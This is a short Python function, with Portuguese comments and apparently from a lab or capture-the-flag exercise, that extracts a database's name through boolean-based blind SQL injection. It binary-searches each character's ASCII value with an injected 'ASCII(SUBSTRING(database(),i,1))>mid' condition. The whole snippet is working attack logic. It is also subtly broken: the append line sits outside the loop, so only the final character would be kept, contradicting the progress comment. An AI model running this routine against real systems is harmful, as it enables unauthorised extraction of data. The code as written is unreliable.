def get_db_name(length):
    db_name = ""
    for i in range(1, length + 1):
        low = 32
        high = 126
        char_code = 0
        while low <= high:
            mid = (low + high) // 2
# Testa se o valor ASCII do caractere atual é maior que 'mid'
            if check_condition(f"ASCII(SUBSTRING(database(),{i},1))>{mid}"):
                low = mid + 1
            else:
                char_code = mid
                high = mid - 1
    db_name += chr(char_code)
# Progresso: e -> ec -> ech -> echo -> ...
    return db_name
